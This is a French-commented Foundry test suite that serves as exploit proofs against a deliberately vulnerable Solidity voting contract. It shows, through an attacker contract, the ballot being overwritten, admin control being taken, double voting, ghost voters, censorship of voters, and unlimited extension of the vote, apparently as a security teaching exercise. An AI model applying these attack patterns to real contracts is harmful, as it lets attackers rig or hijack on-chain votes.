// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Test.sol";
import "../src/DemosVote_vulnerable.sol";
import "../src/DemosVote_Attaquant.sol";

/// Preuves d'exploitation (Étape 2) : chaque test RÉUSSIT quand l'attaque réussit
/// sur le contrat vulnérable.
contract DemosVoteVulnerableTest is Test {
    DemosVote cible;
    DemosVoteAttaquant att;

    address admin = makeAddr("admin");
    address attaquant = makeAddr("attaquant");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address carol = makeAddr("carol");

    event ResultatFinal(string gagnant, uint nombreVotes);
    event VoteExprime(address compte, uint indexOption);

    function setUp() public {
        vm.prank(admin);
        cible = new DemosVote();
        vm.prank(attaquant);
        att = new DemosVoteAttaquant(address(cible));

        string[] memory opts = new string[](3);
        opts[0] = "Pour";
        opts[1] = "Contre";
        opts[2] = "Abstention";

        vm.startPrank(admin);
        cible.creerScrutin("Adopter le budget ?", opts, 24);
        cible.inscrireElecteur(alice);
        cible.inscrireElecteur(bob);
        cible.inscrireElecteur(carol);
        vm.stopPrank();
    }

    // ---------- F1 ----------
    function test_F1_nimporte_qui_ecrase_le_scrutin() public {
        string[] memory opts = new string[](2);
        opts[0] = "Candidat pirate";
        opts[1] = "Autre";
        vm.prank(attaquant);
        att.attaqueF1_ecraserScrutin("Scrutin detourne", opts, 1);

        assertEq(cible.obtenirQuestion(), "Scrutin detourne");
        (, , , , address createur) = cible.scrutin();
        assertEq(createur, address(att));
        assertEq(cible.obtenirOptions().length, 2);
    }

    // ---------- F2 ----------
    function test_F2_etat_incoherent_apres_ecrasement() public {
        vm.prank(alice);
        cible.voter(2); // alice vote "Abstention" (index 2)
        assertEq(cible.totalVotes(), 1);

        vm.prank(attaquant);
        att.attaqueF2_etatIncoherent(); // nouveau scrutin à 2 options

        // totalVotes n'est pas remis à zéro, alors que le nouveau scrutin est vide
        assertEq(cible.totalVotes(), 1);
        assertEq(cible.obtenirResultat(0) + cible.obtenirResultat(1), 0);
        // l'ancien compteur de l'index 2 survit
        assertEq(cible.obtenirResultat(2), 1);
        // alice est bloquée dans le nouveau scrutin (aVote jamais réinitialisé)
        vm.prank(alice);
        vm.expectRevert("A deja vote");
        cible.voter(0);
    }

    // ---------- F3 ----------
    function test_F3a_duree_nulle() public {
        vm.prank(attaquant);
        att.attaqueF3a_dureeNulle();
        vm.warp(block.timestamp + 1);
        vm.prank(alice);
        vm.expectRevert("Vote ferme");
        cible.voter(0);
    }

    function test_F3b_sans_option_cloture_impossible() public {
        vm.prank(attaquant);
        att.attaqueF3b_sansOption();
        vm.prank(alice);
        vm.expectRevert("Option invalide");
        cible.voter(0);
        vm.expectRevert(stdError.indexOOBError);
        cible.cloturerScrutin();
    }

    function test_F3c_cout_gaz_cloture_croit_avec_options() public {
        vm.prank(attaquant);
        att.attaqueF3c_nOptions(10);
        uint g = gasleft();
        cible.cloturerScrutin();
        uint gaz10 = g - gasleft();

        vm.prank(attaquant);
        att.attaqueF3c_nOptions(500);
        g = gasleft();
        cible.cloturerScrutin();
        uint gaz500 = g - gasleft();

        emit log_named_uint("gaz cloture, 10 options ", gaz10);
        emit log_named_uint("gaz cloture, 500 options", gaz500);
        assertGt(gaz500, gaz10 * 10);
    }

    // ---------- F4 ----------
    function test_F4_cloture_prematuree_par_un_tiers() public {
        vm.prank(attaquant);
        att.attaqueF4_cloturerTropTot();
        (, , , bool actif, ) = _scrutinCourt();
        assertFalse(actif);
        vm.prank(alice);
        vm.expectRevert("Le scrutin n'est pas actif");
        cible.voter(0);
    }

    // ---------- F5 ----------
    function test_F5_zero_vote_annonce_option0_gagnante() public {
        vm.expectEmit(false, false, false, true);
        emit ResultatFinal("Pour", 0);
        cible.cloturerScrutin();
    }

    function test_F5_egalite_et_cloture_rejouable() public {
        vm.prank(alice);
        cible.voter(0);
        vm.prank(bob);
        cible.voter(1); // égalité 1-1
        vm.expectEmit(false, false, false, true);
        emit ResultatFinal("Pour", 1); // l'option 0 gagne silencieusement
        cible.cloturerScrutin();
        // rejouable : aucun revert, l'événement est émis une seconde fois
        vm.expectEmit(false, false, false, true);
        emit ResultatFinal("Pour", 1);
        cible.cloturerScrutin();
    }

    // ---------- F6 ----------
    function test_F6_prolongation_illimitee_apres_expiration() public {
        vm.warp(block.timestamp + 25 hours);
        vm.prank(alice);
        vm.expectRevert("Vote ferme");
        cible.voter(0);

        vm.prank(attaquant);
        att.attaqueF6_prolonger(2);
        vm.prank(alice);
        cible.voter(0); // le vote est rouvert

        vm.warp(block.timestamp + 3 hours);
        vm.prank(attaquant);
        att.attaqueF6_prolonger(2); // et ainsi de suite, indéfiniment
        vm.prank(bob);
        cible.voter(0);
        assertEq(cible.obtenirResultat(0), 2);
    }

    function test_F6_raccourcir_le_scrutin() public {
        vm.prank(attaquant);
        att.attaqueF6_prolonger(0);
        vm.warp(block.timestamp + 1);
        vm.prank(alice);
        vm.expectRevert("Vote ferme");
        cible.voter(0);
    }

    // ---------- F7 ----------
    function test_F7_electeurs_fantomes() public {
        vm.startPrank(attaquant);
        att.attaqueF7_creerFantomes(5);
        att.attaqueF7_faireVoterFantomes(1);
        vm.stopPrank();
        assertEq(cible.obtenirResultat(1), 5);
        assertEq(cible.totalVotes(), 5);
    }

    // ---------- F8 ----------
    function test_F8_double_vote_par_reinscription() public {
        vm.prank(attaquant);
        att.attaqueF8_doubleVote(0, 4);
        assertEq(cible.obtenirResultat(0), 4); // 1 électeur = 4 voix
        assertEq(cible.totalVotes(), 4);
    }

    // ---------- F9 ----------
    function test_F9_desinscription_apres_vote_incoherence() public {
        vm.prank(bob);
        cible.voter(1);
        vm.prank(attaquant);
        att.attaqueF9_desinscrire(bob);

        (bool inscrit, bool aVote, uint choix) = cible.electeurs(bob);
        assertFalse(inscrit);
        assertFalse(aVote);
        assertEq(choix, 0);
        // mais le vote reste compté
        assertEq(cible.obtenirResultat(1), 1);
        assertEq(cible.totalVotes(), 1);

        // bob peut être réinscrit et revoter : 1 électeur = 2 voix
        cible.inscrireElecteur(bob);
        vm.prank(bob);
        cible.voter(1);
        assertEq(cible.obtenirResultat(1), 2);
    }

    function test_F9_censure_dun_electeur_legitime() public {
        vm.prank(attaquant);
        att.attaqueF9_desinscrire(carol);
        vm.prank(carol);
        vm.expectRevert("Non inscrit");
        cible.voter(0);
    }

    // ---------- F10 ----------
    function test_F10_prise_de_controle_admin() public {
        assertEq(cible.administrateur(), admin);
        vm.prank(attaquant);
        att.attaqueF10_prendreAdmin();
        assertEq(cible.administrateur(), address(att));
    }

    // ---------- F11 ----------
    function test_F11_annulation_silencieuse() public {
        vm.recordLogs();
        vm.prank(attaquant);
        att.attaqueF11_annuler();
        assertEq(vm.getRecordedLogs().length, 0); // aucun événement
        vm.prank(alice);
        vm.expectRevert("Le scrutin n'est pas actif");
        cible.voter(0);
    }

    // ---------- F12 ----------
    function test_F12_vote_non_secret() public {
        vm.expectEmit(false, false, false, true);
        emit VoteExprime(alice, 2);
        vm.prank(alice);
        cible.voter(2);
        assertEq(att.attaqueF12_espionner(alice), 2);
    }

    // ---------- F13 ----------
    function test_F13_aucune_trace_des_actions_sensibles() public {
        vm.recordLogs();
        vm.startPrank(attaquant);
        att.attaqueF6_prolonger(10);
        att.attaqueF9_desinscrire(alice);
        att.attaqueF10_prendreAdmin();
        att.attaqueF11_annuler();
        vm.stopPrank();
        assertEq(vm.getRecordedLogs().length, 0);
        assertEq(cible.obtenirResultat(99), 0); // pas de contrôle d'indice
    }

    // ---------- utilitaires ----------
    function _scrutinCourt() internal view returns (string memory, uint, uint, bool, address) {
        return cible.scrutin();
    }
}
